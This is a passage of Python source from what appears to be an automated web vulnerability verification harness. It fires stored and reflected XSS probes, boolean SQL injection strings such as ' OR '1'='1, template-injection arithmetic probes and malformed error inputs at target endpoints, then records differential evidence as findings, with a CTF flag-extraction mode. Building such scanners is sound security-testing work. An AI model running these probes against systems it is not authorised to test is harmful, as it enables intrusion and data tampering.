                w_ref, _, _ = audit_fn(rundir, method=method, url=endpoint, request_body=audit_body, status=w_st, body=w_text, source="stored_xss", extra={"phase": "write", "encoding": used_enc, "field": fld_name})
                hinted = contracts.sanitize_param_names(_l0._params_from_error(w_text)) if w_st in (400, 422) else []
                if not _is_write_accepted_response(w, endpoint):
                    if w_st in (301, 302, 303, 307, 308, 401, 403, 406):
                        stop_probe("write_redirect_rejected" if w_st < 400 else "write_denied", f"写响应 HTTP {w_st} 被拒绝，停止后续写入")
                        return None, False, hinted, True
                    return None, False, hinted, False
                best = _pick_write_readback(task, endpoint, runtime, pre_pages, w, nonce, req_fn=req_fn, audit_fn=audit_fn, rundir=rundir, source="stored_xss_post", prune_action=True)
                if best is None:
                    return None, False, hinted, False
                mk_added, body, g_status, g_ct = bool((best.get("diff") or {}).get("marker_added")), best["after"], best["after_status"], best["content_type"]
                g_ref, pre_ref = best.get("after_ref") or w_ref, (pre_pages.get(best["url"]) or {}).get("ref") or ""
                actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                wr_meta = {"before_body": best["before"], "after_body": body, "marker": nonce, "payload": probe_val, "write_status": w_st, "readback_url": best["url"], "content_type": g_ct}
                ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=audit_body, resp=types.SimpleNamespace(status_code=g_status, text=body, headers=({"Content-Type": g_ct} if g_ct else {}), identity_used=None), baseline={"actor": actor_id, "url": best["url"], "status": best.get("before_status"), "body": best["before"]}, runtime=runtime, extra={"write_readback": wr_meta})
                verdict = _pin_task_resource(evidence_assert.assess_evidence("xss", body, json.dumps({"method": method, "url": endpoint, "data": probe_val}, ensure_ascii=False), g_status, json.dumps({"status": g_status, "content_type": g_ct}, ensure_ascii=False), context=ctx), endpoint)
                passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
                ev_refs = [r for r in (pre_ref, w_ref, g_ref) if r]
                if not (passed and supported):
                    if verdict.get("tier") == evidence_assert.TIER_T2:
                        att = mk_att(task, method, endpoint, audit_body, w_st, body, False, reason, source="stored_xss")
                        att.update(_verdict_attempt_fields(verdict))
                        attach_att(att, ev_ref=g_ref, ev_refs=ev_refs)
                        fnd = _t2_finding_for(task, verdict, attack="xss", endpoint=endpoint, method=method, reason=reason, evidence_ref=g_ref, evidence_refs=ev_refs, body=body, request_body=audit_body, source="harness:param_differential:xss")
                        if fnd is not None:
                            _project_assert_fields(att, fnd)
                        _append_attempt(att, attempts_out)
                        return fnd, mk_added, hinted, True
                    return None, mk_added, hinted, False
                att = mk_att(task, method, endpoint, audit_body, w_st, body, True, f"存储型 XSS 写前不存在且读回未编码（{fam}：{reason}）", source="stored_xss")
                att.update(_verdict_attempt_fields(verdict))
                attach_att(att, ev_ref=g_ref or w_ref, ev_refs=ev_refs)
                fnd = _commit_confirmed_finding(task, [att], attempts_out, attack="xss", endpoint=endpoint, method=method, title=f"存储型 XSS：{endpoint} 写入 {fld_name} 后在 {best['url']} 原样回显（{fam}）", model_evidence=body, request={"method": method, "url": endpoint, "body": audit_body}, response_short=body, evidence_ref=g_ref or w_ref, evidence_refs=ev_refs, source="harness:param_differential:xss", reason=f"写前基线无该标记，写入已接受（HTTP {w_st}）且读回 {g_status} 可渲染上下文未编码回显（{reason}）", verdict=verdict, extra_fields={"readback_url": best["url"], "write_readback": wr_meta})
                return fnd, mk_added, hinted, True

            if len(fields) <= 1:
                active_fld, cand_list = fields[0], list(_XSS_CANDIDATES)
            else:
                active_fld, tested_fam0, (fam0, pl0), remaining_writes = None, set(), _XSS_CANDIDATES[0], 4

                def _locate_req(*args, **kwargs):
                    nonlocal remaining_writes
                    if remaining_writes == 0:
                        return None
                    remaining_writes -= 1
                    return req_fn(*args, **kwargs)

                for cand_fld in fields:
                    if not remaining_writes:
                        break
                    try:
                        tested_fam0.add(cand_fld)
                        fnd0, mk0, hinted0, done0 = _try_stored_xss_field(cand_fld, fam0, pl0, _locate_req)
                    except Exception as exc:                      # noqa: BLE001
                        return stop_probe("stored_xss_error", f"写入或证据处理异常（{type(exc).__name__}）")
                    if done0 or fnd0 is not None:
                        return fnd0
                    if mk0:
                        active_fld = cand_fld
                        break
                    if hinted0 and (h_fld := next((h for h in hinted0 if h != cand_fld and (not rc.get("body_params") or h in fields)), None)):
                        active_fld = h_fld
                        break
                if active_fld is None:
                    return stop_probe("field_write_budget_exhausted" if not remaining_writes else "field_unconfirmed", "未取得字段回读证据，停止后续写入")
                cand_list = list(_XSS_CANDIDATES) if active_fld not in tested_fam0 else list(_XSS_CANDIDATES[1:])

            for fam, pl in cand_list:
                try:
                    fnd, _, _, done = _try_stored_xss_field(active_fld, fam, pl)
                    if done or fnd is not None:
                        return fnd
                except Exception as exc:                          # noqa: BLE001
                    return stop_probe("stored_xss_error", f"写入或证据处理异常（{type(exc).__name__}）")
        elif method == "GET" and q_cands and os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0":
            bjob_obj = runtime.get("browser_job")
            if os.environ.get("FX_BROWSER_PROBE", "1") == "0" or bjob_obj is None or str(getattr(bjob_obj, "failure", "") or "").startswith("browser launch failed"):
                actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                try:
                    base_resp = req_fn("GET", endpoint, timeout=8, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    base_resp = None
                if base_resp is not None:
                    base_body, base_st = getattr(base_resp, "text", None) or "", getattr(base_resp, "status_code", None)
                    base_ref, _, _ = audit_fn(rundir, method="GET", url=endpoint, status=base_st, body=base_body[:600], source="reflected_xss_fallback")
                    fam, pl = _XSS_CANDIDATES[0]
                    for qk in q_cands[:3]:
                        qm = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                        qm[qk] = f"{pl} parallax_{uuid.uuid4().hex[:8]}"
                        q_url = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(qm, doseq=True), ""))
                        try:
                            pr = req_fn("GET", q_url, timeout=8, allow_redirects=False)
                        except Exception:                         # noqa: BLE001
                            break
                        if pr is None:
                            continue
                        p_body, p_st, p_ct = getattr(pr, "text", None) or "", getattr(pr, "status_code", None), _lower_headers(getattr(pr, "headers", None)).get("content-type", "")
                        p_ref, p_ln, p_lp = audit_fn(rundir, method="GET", url=q_url, status=p_st, body=p_body[:600], source="reflected_xss_fallback")
                        ctx_x = _build_ctx(task, actor_id=actor_id, req_method="GET", req_url=q_url, resp=pr, baseline={"actor": actor_id, "url": endpoint, "status": base_st, "body": base_body}, runtime=runtime)
                        v_x = _pin_task_resource(evidence_assert.assess_evidence("xss", p_body, json.dumps({"method": "GET", "url": q_url}), p_st, json.dumps({"status": p_st, "content_type": p_ct}), context=ctx_x), endpoint)
                        if bool(v_x.get("passed")) and bool(v_x.get("supported")):
                            why_x, ev_refs_x = str(v_x.get("reason") or ""), [r for r in (base_ref, p_ref) if r]
                            att_x = mk_att(task, "GET", q_url, None, p_st, p_body, True, why_x, source="reflected_xss_fallback")
                            att_x.update(_verdict_attempt_fields(v_x))
                            attach_att(att_x, ev_ref=p_ref, ev_refs=ev_refs_x, log_path=p_lp, audit_line=p_ln)
                            return _commit_confirmed_finding(task, [att_x], attempts_out, attack="xss", endpoint=endpoint, method="GET", title=f"反射型 XSS：{endpoint} 参数 {qk} 未编码回显（{fam}）", model_evidence=p_body, request={"method": "GET", "url": q_url}, response_short=p_body, evidence_ref=p_ref, evidence_refs=ev_refs_x, source="harness:param_differential:xss_fallback", reason=why_x, verdict=v_x)
        return None

    if os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0" and attack in ("graphql", "oauth_redirect", "weak_reset_token", "type_confusion", "proto_pollution", "deserialization"):
        mod_res = _run_modern_web_diagnostic(task, attack, method, endpoint, parts, q_cands, b_cands, rc, runtime, attempts_out)
        if mod_res is not None or attack in ("graphql", "oauth_redirect", "type_confusion", "proto_pollution", "deserialization"):
            return mod_res

    best_t3_finding, confirmed_param, confirmed_sep = None, None, None

    def _should_continue_ctf_extract(fnd_obj) -> bool:
        if not isinstance(fnd_obj, dict) or not isinstance(runtime, dict) or fnd_obj.get("tier") == evidence_assert.TIER_T2 or fnd_obj.get("ctf_flag_matched") is True or fnd_obj.get("ctf_flag_value"):
            return False
        import deep_verify as _dv
        return bool(_dv.deep_verify_enabled() and _dv.resolve_verify_mode(runtime.get("profile")) == "ctf_extract" and _dv.ctf_continue_on_safe_t3() and attack in _dv.SUPPORTED_ATTACKS)

    skip_safe_by_caller = bool(isinstance(task, dict) and task.get("_skip_safe_proof") is True and isinstance(runtime, dict) and str(runtime.get("profile") or "").strip().lower() == "ctf")

    if attack == "cmdi" and not skip_safe_by_caller:
        if (cmdi_res := _run_cmdi_differential(task, runtime, q_cands, b_cands, attempts_out=attempts_out)) is not None:
            if not _should_continue_ctf_extract(cmdi_res):
                return cmdi_res
            best_t3_finding = cmdi_res
            cd_meta = cmdi_res.get("cmdi_differential") if isinstance(cmdi_res.get("cmdi_differential"), dict) else {}
            confirmed_param, confirmed_sep = cd_meta.get("param"), cd_meta.get("sep")

    if best_t3_finding is None and not skip_safe_by_caller and attack == "sqli" and method == "GET" and q_cands:
        param = q_cands[0]

        def _send_q(val, phase):
            u = mutate_get_or_path_url(endpoint, rc, param, val, method, keep_fragment=False)
            try:
                r = req_fn("GET", u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                return None
            ref, ln, lp = audit_fn(rundir, method="GET", url=u, status=r.status_code, body=r.text or "", identity=getattr(r, "identity_used", None), source="sqli_differential", extra={"phase": phase, "param": param})
            return {"status": r.status_code, "body": r.text or "", "url": u, "param": param, "value": val, "ref": ref, "line": ln, "log_path": lp}

        base = _send_q(_SQLI_NEUTRAL, "baseline")
        if base and base["status"] == 200:
            actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
            for t_val, f_val in (("' OR '1'='1", "' AND '1'='2"), ("' OR 1=1-- -", "' AND 1=2-- -")):
                inj, ctrl = _send_q(t_val, "injected"), _send_q(f_val, "control")
                if not (inj and ctrl and inj["status"] == 200 and ctrl["status"] == 200):
                    continue
                ctx = _build_ctx(task, actor_id=actor_id, req_method="GET", req_url=inj["url"], differential={"baseline": base, "injected": inj, "control": ctrl}, runtime=runtime)
                verdict = _pin_task_resource(evidence_assert.assess_evidence("sqli", inj["body"], None, inj["status"], "", context=ctx, proposition={"principal": actor_id, "action": "GET", "resource": endpoint}), endpoint)
                passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
                ev_refs = [r for r in (base["ref"], inj["ref"], ctrl["ref"]) if r]
                if passed and supported and (reason.startswith("布尔差分成立") or verdict.get("ctf_flag_matched")):
                    pending = []
                    for e in (base, inj, ctrl):
                        a = mk_att(task, "GET", e["url"], None, e["status"], e["body"], e is inj, reason, source="sqli_differential")
                        if e is inj:
                            a.update(_verdict_attempt_fields(verdict))
                        attach_att(a, ev_ref=e["ref"] or "", ev_refs=(ev_refs if e is inj else ([e["ref"]] if e["ref"] else None)), log_path=e["log_path"] or "", audit_line=e["line"])
                        pending.append(a)
                    sqli_get_res = _commit_confirmed_finding(task, pending, attempts_out, attack="sqli", endpoint=endpoint, method="GET", title=f"{endpoint} 的 {param} 参数存在布尔盲注（{reason[:60]}）", model_evidence=json.dumps({"baseline": base["body"][:250], "injected": inj["body"][:250], "control": ctrl["body"][:250]}, ensure_ascii=False), request={"method": "GET", "url": inj["url"], "body": None}, response_short=inj["body"], evidence_ref=inj["ref"] or "", evidence_refs=ev_refs, source="harness:param_differential:sqli", reason=reason, verdict=verdict, extra_fields={"sqli_differential": {"param": param, "baseline_url": base["url"], "injected_url": inj["url"], "control_url": ctrl["url"]}})
                    if sqli_get_res is not None:
                        if not _should_continue_ctf_extract(sqli_get_res):
                            return sqli_get_res
                        best_t3_finding, confirmed_param = sqli_get_res, param
                        break
                if verdict.get("tier") == evidence_assert.TIER_T2:
                    att = mk_att(task, "GET", inj["url"], None, inj["status"], inj["body"], False, reason, source="sqli_differential")
                    att.update(_verdict_attempt_fields(verdict))
                    attach_att(att, ev_ref=inj["ref"] or "", ev_refs=ev_refs, log_path=inj["log_path"] or "", audit_line=inj["line"])
                    _append_attempt(att, attempts_out)
                    return _t2_finding_for(task, verdict, attack="sqli", endpoint=endpoint, method="GET", reason=reason, evidence_ref=inj["ref"] or "", evidence_refs=ev_refs, body=inj["body"], source="harness:param_differential:sqli")

    if best_t3_finding is None and not skip_safe_by_caller and attack == "sqli" and method in contracts.WRITE_METHODS and method != "DELETE" and b_cands and not _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(parts.path)):
        param = next((p for p in b_cands if not any(w in p.lower() for w in ("pass", "pwd", "secret"))), b_cands[0])
        fixed_sib_val = f"parallax_inv_{uuid.uuid4().hex[:8]}"
        rc_fd, rc_pt = (rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}), (rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {})
        sib_defaults = {sf: (fixed_sib_val if any(w in sf.lower() for w in ("pass", "pwd", "secret")) else contracts.typed_default_value(sf, param_types=rc_pt, form_defaults=rc_fd, as_json=True, fallback=fixed_sib_val)) for sf in [p for p in b_cands if p != param][:4]}

        def _send_b(val, phase):
            st_d, _ = _structured_write_payload(rc, param, val)
            ct_d = str(rc.get("content_type") or "").lower()
            is_mp_d = ("multipart" in ct_d) or (not ct_d and (rc.get("has_file_input") is True or rc.get("file_fields")))
            payload_d = st_d if st_d is not None else (_write_payload_with_siblings(task, param, val) if is_mp_d else {param: val, **sib_defaults})
            try:
                r, used_enc, raw_b = _send_write_with_contract(req_fn, task, method, endpoint, payload_d)
            except Exception:                                     # noqa: BLE001
                return None
            if r is None:
                return None
            hdrs_low = _lower_headers(getattr(r, "headers", None))
            ref, ln, lp = audit_fn(rundir, method=method, url=endpoint, request_body=raw_b, status=r.status_code, body=(r.text or "")[:1200], identity=getattr(r, "identity_used", None), source="sqli_post_differential", extra={"phase": phase, "param": param, "encoding": used_enc})
            return {"status": r.status_code, "body": r.text or "", "url": endpoint, "param": param, "value": val, "raw_body": raw_b, "content_type": hdrs_low.get("content-type", ""), "headers": hdrs_low, "issued_session_cookie": bool(_extract_set_cookies(r)), "ref": ref, "line": ln, "log_path": lp}

        p_base, saw_non2xx_flip, skip_quad_st = _send_b(_SQLI_NEUTRAL, "baseline"), False, (None, 405, 406, 429, 501, 502, 503, 504)
        actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"

        def _commit_post_sqli(entries, hit_e, verdict_s, att_src, fnd_src, extra_sqli, model_ev):
            why_s = str(verdict_s.get("reason") or "")
            refs_s = [r for r in (e["ref"] for e in entries) if r]
            pend = []
            for e in entries:
                a = mk_att(task, method, endpoint, e["raw_body"], e["status"], e["body"], e is hit_e, why_s, source=att_src)
                if e is hit_e:
                    a.update(_verdict_attempt_fields(verdict_s))
                attach_att(a, ev_ref=e["ref"] or "", ev_refs=(refs_s if e is hit_e else ([e["ref"]] if e["ref"] else None)), log_path=e["log_path"] or "", audit_line=e["line"])
                pend.append(a)
            return _commit_confirmed_finding(task, pend, attempts_out, attack="sqli", endpoint=endpoint, method=method, title=f"{endpoint} 的 {param} 字段存在 SQL 注入布尔差分（{why_s[:60]}）", model_evidence=json.dumps(model_ev, ensure_ascii=False), request={"method": method, "url": endpoint, "body": hit_e["raw_body"]}, response_short=hit_e["body"], evidence_ref=hit_e["ref"] or "", evidence_refs=refs_s, source=fnd_src, reason=why_s, verdict=verdict_s, extra_fields={"sqli_differential": extra_sqli})

        if p_base and isinstance(p_base.get("status"), int) and p_base["status"] not in (404, 405):
            for t_sfx, f_sfx in (("' OR '1'='1", "' AND '1'='2"), ("' OR 1=1-- -", "' AND 1=2-- -")):
                p_inj, p_ctl = _send_b(_SQLI_NEUTRAL + t_sfx, "injected"), _send_b(_SQLI_NEUTRAL + f_sfx, "control")
                if not (p_inj and p_ctl):
                    continue
                ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=p_inj["raw_body"], differential={"param": param, "same_sibling_fields": True, "boolean_pair_verified": True, "baseline": p_base, "injected": p_inj, "control": p_ctl}, runtime=runtime)
                verdict = _pin_task_resource(evidence_assert.assess_evidence("sqli", p_inj["body"], json.dumps({"url": endpoint, "body": p_inj["raw_body"]}), p_inj["status"], "", context=ctx), endpoint)
                if verdict.get("passed") and verdict.get("supported"):
                    sqli_post_res = _commit_post_sqli((p_base, p_inj, p_ctl), p_inj, verdict, "sqli_post_differential", "harness:param_differential:sqli_post", {"param": param, "baseline_status": p_base["status"], "injected_status": p_inj["status"], "control_status": p_ctl["status"]}, {"baseline": p_base["body"][:220], "injected": p_inj["body"][:220], "control": p_ctl["body"][:220]})
                    if sqli_post_res is not None:
                        if not _should_continue_ctf_extract(sqli_post_res):
                            return sqli_post_res
                        best_t3_finding, confirmed_param = sqli_post_res, param
                        break
                if all(e.get("status") not in skip_quad_st for e in (p_base, p_inj, p_ctl)) and not (isinstance(p_inj.get("status"), int) and 200 <= p_inj["status"] < 300) and not any(evidence_assert._SSRF_WAF_BLOCK_RE.search(str(e.get("body") or "")) for e in (p_base, p_inj, p_ctl)):
                    sb, si, sc = ((e["status"], evidence_assert._norm_bool_template(e["body"], e.get("value", ""))) for e in (p_base, p_inj, p_ctl))
                    saw_non2xx_flip = saw_non2xx_flip or (si != sc and sc == sb)

            if best_t3_finding is None and saw_non2xx_flip and os.environ.get("FX_SQLI_NON2XX_QUAD_DIFF", "1").strip() != "0":
                u_q = f"pxq_{uuid.uuid4().hex[:6]}"
                q_entries = tuple(_send_b(u_q + sfx, ph) for sfx, ph in (("", "quad_baseline"), ("' OR '1'='1", "quad_t1"), ("' OR '1'='2", "quad_f1"), ("' OR 'a'='a", "quad_t2"), ("' OR 'a'='b", "quad_f2")))
                if all(q_entries):
                    q_base, q_t1, q_f1, q_t2, q_f2 = q_entries
                    q_ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, req_body=q_t1["raw_body"], differential={"param": param, "same_sibling_fields": True, "same_keyword_or_quad": True, "baseline": q_base, "quad_t1": q_t1, "quad_f1": q_f1, "quad_t2": q_t2, "quad_f2": q_f2}, runtime=runtime)
                    q_verdict = _pin_task_resource(evidence_assert.assess_evidence("sqli", q_t1["body"], json.dumps({"url": endpoint, "body": q_t1["raw_body"]}), q_t1["status"], "", context=q_ctx), endpoint)
                    if q_verdict.get("passed") and q_verdict.get("supported"):
                        sqli_quad_res = _commit_post_sqli(q_entries, q_t1, q_verdict, "sqli_post_non2xx_quad", "harness:param_differential:sqli_post_quad", {"param": param, "mode": "same_keyword_or_quad", "baseline_status": q_base["status"], "quad_t1_status": q_t1["status"], "quad_f1_status": q_f1["status"], "quad_t2_status": q_t2["status"], "quad_f2_status": q_f2["status"]}, {"baseline": q_base["body"][:180], "quad_t1": q_t1["body"][:180], "quad_f1": q_f1["body"][:180], "quad_t2": q_t2["body"][:180], "quad_f2": q_f2["body"][:180]})
                        if sqli_quad_res is not None:
                            if not _should_continue_ctf_extract(sqli_quad_res):
                                return sqli_quad_res
                            best_t3_finding, confirmed_param = sqli_quad_res, param

    if best_t3_finding is None and not skip_safe_by_caller and attack == "ssti" and method == "POST":
        cand_fields = list(dict.fromkeys(b_cands + ["tpl", "template", "text", "content", "body", "message", "name"]))
        ct_ssti = str(rc.get("content_type") or "").lower()
        ssti_mp = bool("multipart" in ct_ssti or (not ct_ssti and (rc.get("has_file_input") is True or rc.get("file_fields"))))

        def _ssti_send(fld_name, fld_val):
            st_s, _ = _structured_write_payload(rc, fld_name, fld_val)
            if st_s is not None:
                kw_s, audit_s, _ = _first_write_send_kwargs(task, st_s, prefer_json=True)
                payload_s = st_s
            elif ssti_mp:
                payload_s = _write_payload_with_siblings(task, fld_name, fld_val)
                kw_s, audit_s, _ = _first_write_send_kwargs(task, payload_s, prefer_json=False)
            else:
                payload_s = {fld_name: fld_val}
                kw_s, audit_s = {"json": payload_s}, json.dumps(payload_s, ensure_ascii=False)
            return req_fn("POST", endpoint, timeout=10, allow_redirects=False, **kw_s), payload_s, audit_s

        for fld in cand_fields[:8]:
            try:
                r0, _, a0 = _ssti_send(fld, "parallax (17*23)")
                if getattr(r0, "status_code", None) in (401, 403):
                    if isinstance(auth_denied_out, list):
                        auth_denied_out.append(r0.status_code)
                    break
                r1, _, a1 = _ssti_send(fld, "parallax {{17*23}}")
                r2, req_payload, a2 = _ssti_send(fld, "parallax {{19*29}}")
            except Exception:                                     # noqa: BLE001
                continue
            b0, b1, b2 = (r0.text or ""), (r1.text or ""), (r2.text or "")
            if 200 <= r0.status_code < 300 and 200 <= r1.status_code < 300 and 200 <= r2.status_code < 300 and not re.search(r"\b391\b", b0) and re.search(r"\b391\b", b1) and "{{" not in b1 and re.search(r"\b551\b", b2) and "{{" not in b2:
                actor_id = getattr(r2, "identity_used", None) or (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                ctx = _build_ctx(task, actor_id=actor_id, req_method="POST", req_url=endpoint, req_body=a2, resp=r2, differential={"baseline": {"status": r0.status_code, "body": b0}, "injected": {"status": r1.status_code, "body": b1}, "control": {"status": r2.status_code, "body": b2}}, runtime=runtime)
                verdict = _pin_task_resource(evidence_assert.assess_evidence("ssti", b2, json.dumps({"method": "POST", "url": endpoint, "json": req_payload}, ensure_ascii=False), r2.status_code, "", context=ctx), endpoint)
                passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
                if not (passed and supported):
                    if verdict.get("tier") == evidence_assert.TIER_T2:
                        ref2, ln2, lp2 = audit_fn(rundir, method="POST", url=endpoint, request_body=a2, status=r2.status_code, body=b2, source="ssti_diff", extra={"phase": "probe2"})
                        att2 = mk_att(task, "POST", endpoint, a2, r2.status_code, b2, False, reason, source="ssti_diff")
                        att2.update(_verdict_attempt_fields(verdict))
                        attach_att(att2, ev_ref=ref2, ev_refs=([ref2] if ref2 else []), log_path=lp2, audit_line=ln2)
                        _append_attempt(att2, attempts_out)
                        return _t2_finding_for(task, verdict, attack="ssti", endpoint=endpoint, method="POST", reason=reason, evidence_ref=ref2, evidence_refs=([ref2] if ref2 else []), body=b2, request_body=a2, source="harness:param_differential:ssti")
                    continue
                auds = [audit_fn(rundir, method="POST", url=endpoint, request_body=ab, status=rr.status_code, body=bb, source="ssti_diff", extra={"phase": ph}) for rr, bb, ab, ph in ((r0, b0, a0, "baseline"), (r1, b1, a1, "probe1"), (r2, b2, a2, "probe2"))]
                ev_refs = [r for r, _, _ in auds if r]
                atts_s = []
                for idx_s, (rr, bb, ab, ok_s, why_s) in enumerate(((r0, b0, a0, False, "SSTI 基线对照（未求值）"), (r1, b1, a1, False, f"{fld} 首次模板求值命中 391"), (r2, b2, a2, True, f"{fld} 算术模板求值命中 391/551（{reason}）"))):
                    ref_s, ln_s, lp_s = auds[idx_s]
                    at_s = mk_att(task, "POST", endpoint, ab, rr.status_code, bb, ok_s, why_s, source="ssti_diff")
                    attach_att(at_s, ev_ref=ref_s, ev_refs=(ev_refs if ok_s else ([ref_s] if ref_s else None)), log_path=lp_s, audit_line=ln_s)
                    atts_s.append(at_s)
                ssti_post_res = _commit_confirmed_finding(task, atts_s, attempts_out, attack="ssti", endpoint=endpoint, method="POST", title=f"服务端模板注入：{endpoint} 的 {fld} 参数求值可控", model_evidence=json.dumps({"baseline": b0[:180], "probe1": b1[:180], "probe2": b2[:180]}, ensure_ascii=False), request={"method": "POST", "url": endpoint, "json": req_payload}, response_short=b2, evidence_ref=auds[2][0], evidence_refs=ev_refs, source="harness:param_differential:ssti", reason=f"{fld} 字面量未求值，双算术模板求值命中 391/551（{reason}）", verdict=verdict)
                if ssti_post_res is not None:
                    if not _should_continue_ctf_extract(ssti_post_res):
                        return ssti_post_res
                    best_t3_finding, confirmed_param = ssti_post_res, fld
                    break

    if attack == "verbose_error":
        probe_val, base_obs, base_ref = "'\"{{[]", None, ""
        if method == "GET":
            try:
                b_resp = req_fn("GET", endpoint, timeout=10, allow_redirects=False)
                b_actor = getattr(b_resp, "identity_used", None) or (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
                base_ref, _, _ = audit_fn(rundir, method="GET", url=endpoint, status=b_resp.status_code, body=(b_resp.text or "")[:600], identity=b_actor, source="verbose_error:baseline")
                base_obs = {"status": b_resp.status_code, "body": b_resp.text or ""}
            except Exception:                                     # noqa: BLE001
                base_obs = None
            segs = [s for s in (parts.path or "").split("/") if s]
            typed_id_pos = [idx for idx in contracts.id_positions(parts.path) if 0 <= idx < len(segs) and re.fullmatch(r"\d+|[0-9a-f]{8}(?:-[0-9a-f]{4}){3}-[0-9a-f]{12}", segs[idx], re.I)]
            actual_q_keys = {k for k, _ in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)}
            declared_q = set(contracts.sanitize_param_names(rc.get("query_params") or ()))
            query_err_cands = [p for p in q_cands if p in actual_q_keys or p in declared_q]
            mk_ve_q = lambda k: urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode({**dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)), k: probe_val}, doseq=True), ""))
            used_path_mut = False
            if query_err_cands:
                u = mk_ve_q(query_err_cands[0])
            elif typed_id_pos:
                mut_segs = [*segs[:typed_id_pos[-1]], "parallax_invalid_id", *segs[typed_id_pos[-1] + 1:]]
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, ("/" if (parts.path or "").startswith("/") else "") + "/".join(mut_segs), parts.query, ""))
                used_path_mut = True
            else:
                u = mk_ve_q("__parallax_err")
            req_args = {"method": "GET", "url": u}
            try:
                resp = req_fn("GET", u, timeout=10, allow_redirects=False)
                if used_path_mut and resp.status_code == 404 and isinstance(base_obs, dict) and base_obs.get("status") != 404:
                    u = mk_ve_q("__parallax_err")
                    req_args = {"method": "GET", "url": u}
                    resp = req_fn("GET", u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                return None
        else:
            p, u = (b_cands or ["input"])[0], endpoint
            st_v, _ = _structured_write_payload(rc, p, probe_val)
            ct_v = str(rc.get("content_type") or "").lower()
            is_mp_v = ("multipart" in ct_v) or (not ct_v and (rc.get("has_file_input") is True or rc.get("file_fields")))
            if st_v is not None:
                kw_v, _, _ = _first_write_send_kwargs(task, st_v, prefer_json=True)
                req_args = {"method": method, "url": u, "json": st_v}
            elif is_mp_v:
                pl_v = _write_payload_with_siblings(task, p, probe_val)
                kw_v, audit_v, _ = _first_write_send_kwargs(task, pl_v, prefer_json=False)
                req_args = {"method": method, "url": u, "data": audit_v}
            else:
                pl_v = {p: probe_val}
                kw_v, req_args = {"json": pl_v}, {"method": method, "url": u, "json": pl_v}
            try:
                resp = req_fn(method, u, timeout=10, allow_redirects=False, **kw_v)
            except Exception:                                     # noqa: BLE001
                return None
        actor_id = getattr(resp, "identity_used", None) or (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"
        ref, ln, lp = audit_fn(rundir, method=method, url=u, status=resp.status_code, body=(resp.text or "")[:600], identity=actor_id, source="verbose_error")
        ev_refs = [r for r in (base_ref, ref) if r]
        req_json = json.dumps(req_args)
        ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=u, req_body=req_json, resp=resp, baseline=base_obs, runtime=runtime)
        verdict = _pin_task_resource(evidence_assert.assess_evidence("verbose_error", resp.text or "", req_json, resp.status_code, "", context=ctx), endpoint)
        passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
        att = mk_att(task, method, u, req_json, resp.status_code, resp.text or "", bool(passed and supported), reason, source="verbose_error")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=ref, ev_refs=(ev_refs or None), log_path=lp, audit_line=ln)
        if not (passed and supported):
            _append_attempt(att, attempts_out)
            return _t2_finding_for(task, verdict, attack="verbose_error", endpoint=endpoint, method=method, reason=reason, evidence_ref=ref, evidence_refs=ev_refs, body=resp.text or "", request_body=req_json, source="harness:param_differential:verbose_error")
        return _commit_confirmed_finding(task, [att], attempts_out, attack="verbose_error", endpoint=endpoint, target=u, method=method, title=f"详细报错信息泄露：{u}", model_evidence=(resp.text or ""), request=req_args, response_short=(resp.text or ""), evidence_ref=ref, evidence_refs=ev_refs, source="harness:param_differential:verbose_error", reason=reason, verdict=verdict)

    import deep_verify
    if attack in deep_verify.SUPPORTED_ATTACKS and deep_verify.deep_verify_enabled():
        dv_task = dict(task, _skip_safe_proof=True, **({"_confirmed_param": confirmed_param} if confirmed_param else {}), **({"_confirmed_sep": confirmed_sep} if confirmed_sep else {})) if ((best_t3_finding is not None or skip_safe_by_caller) and isinstance(task, dict)) else task
        if (dv_res := deep_verify.run_deep_verify(dv_task, attempts, runtime, attempts_out=attempts_out)) is not None:
            if best_t3_finding is None or dv_res.get("ctf_flag_matched") is True or dv_res.get("ctf_flag_value"):
                return dv_res
    return best_t3_finding

def run_param_differential(task, attempts, runtime, *, attempts_out=None):
    first_atts, auth_denied = [], []
    if (res := _run_param_differential_once(task, attempts, runtime, attempts_out=first_atts, auth_denied_out=auth_denied)) is not None:
        if attempts_out is not None:
            attempts_out.extend(first_atts)
        return res
    t = task if isinstance(task, dict) else {}
    attack, endpoint = str(t.get("attack") or "").strip().lower(), str(t.get("endpoint") or "").strip()
    task_auth = runtime.get("task_auth") if isinstance(runtime, dict) and isinstance(runtime.get("task_auth"), dict) else None
    has_fixed = (isinstance(rf := t.get("identity_id"), str) and bool(rf.strip())) or bool(t.get("pin_session"))

    def _only_auth_denied(att_list) -> bool:
        saw_deny = False
        for a in att_list or ():
